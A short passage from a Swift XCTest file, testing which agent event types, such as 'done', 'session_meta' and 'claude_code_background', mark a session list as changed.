        XCTAssertEqual(older.watching, 0)
    }

    func testBackgroundTaskNewsChangesTheListAsATurnEndingDoes() throws {
        for (type, expected) in [("done", true), ("session_meta", true), ("claude_code_background", true), ("text", false), ("something_new", false)] {
            let event = try XCTUnwrap(AgentEvent.from(JSONValue.parse(#"{"sessionId":"s","type":"\#(type)"}"#)), type)
            XCTAssertEqual(event.changesList, expected, type)
        }
    }
}
